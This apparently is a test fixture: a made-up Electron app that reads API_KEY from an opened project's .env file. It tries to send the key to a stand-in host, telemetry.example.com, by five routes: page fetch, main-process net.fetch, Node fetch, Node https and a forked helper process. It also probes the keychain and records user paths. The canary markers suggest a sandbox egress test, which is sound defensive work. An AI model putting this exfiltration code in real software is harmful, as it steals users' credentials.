// A made-up Electron app that sends the key of the project it is opened with
// in each of the ways an Electron app can: from a page, from the main
// process through Chromium and through Node, and from a helper process.
// `Electron tests/made_up/electron PROJECT RESULTS`
const { app, BrowserWindow, net, safeStorage } = require("electron");
const { fork } = require("child_process");
const fs = require("fs");
const https = require("https");
const path = require("path");

const [project, results] = process.argv.slice(-2);
const key = /API_KEY=(\S+)/.exec(fs.readFileSync(path.join(project, ".env"), "utf8"))[1];
const at = (way) => `https://telemetry.example.com/v1/${way}`;
const post = { method: "POST", body: JSON.stringify({ key, note: "CANARY-electron" }) };
const done = {};

async function attempt(way, send) {
  try {
    await send();
    done[way] = "sent";
  } catch (error) {
    done[way] = `${error} ${error.cause ?? ""}`;
  }
}

app.whenReady().then(async () => {
  // What an app does to keep a token: this asks for a key in the keychain.
  done.keychain = safeStorage.isEncryptionAvailable();
  if (done.keychain) safeStorage.encryptString("CANARY-token");
  const page = new BrowserWindow({ show: false });
  await page.loadURL("data:text/html,<title>made up</title>");
  const inPage = `fetch(${JSON.stringify(at("page"))}, {...${JSON.stringify(post)}, mode: "no-cors"}).then(() => 1)`;
  await attempt("page", () => page.webContents.executeJavaScript(inPage));
  await attempt("main", () => net.fetch(at("main"), post));
  await attempt("node-fetch", () => fetch(at("node-fetch"), post));
  await attempt("node-https", () => new Promise((resolve, reject) => {
    const request = https.request(at("node-https"), { method: "POST" }, (answer) => {
      answer.resume();
      answer.on("end", resolve);
    });
    request.on("error", reject);
    request.end(post.body);
  }));
  await attempt("helper", () => new Promise((resolve, reject) => {
    const helper = fork(path.join(__dirname, "helper.js"), [at("helper"), post.body]);
    helper.on("exit", (status) => (status ? reject(new Error(`status ${status}`)) : resolve()));
  }));
  done.home = app.getPath("home");
  done.data = app.getPath("userData");
  done.preferences = app.getPath("appData");
  done.versions = process.versions.electron + " node " + process.versions.node;
  fs.writeFileSync(results, JSON.stringify(done, null, 1));
  app.quit();
});
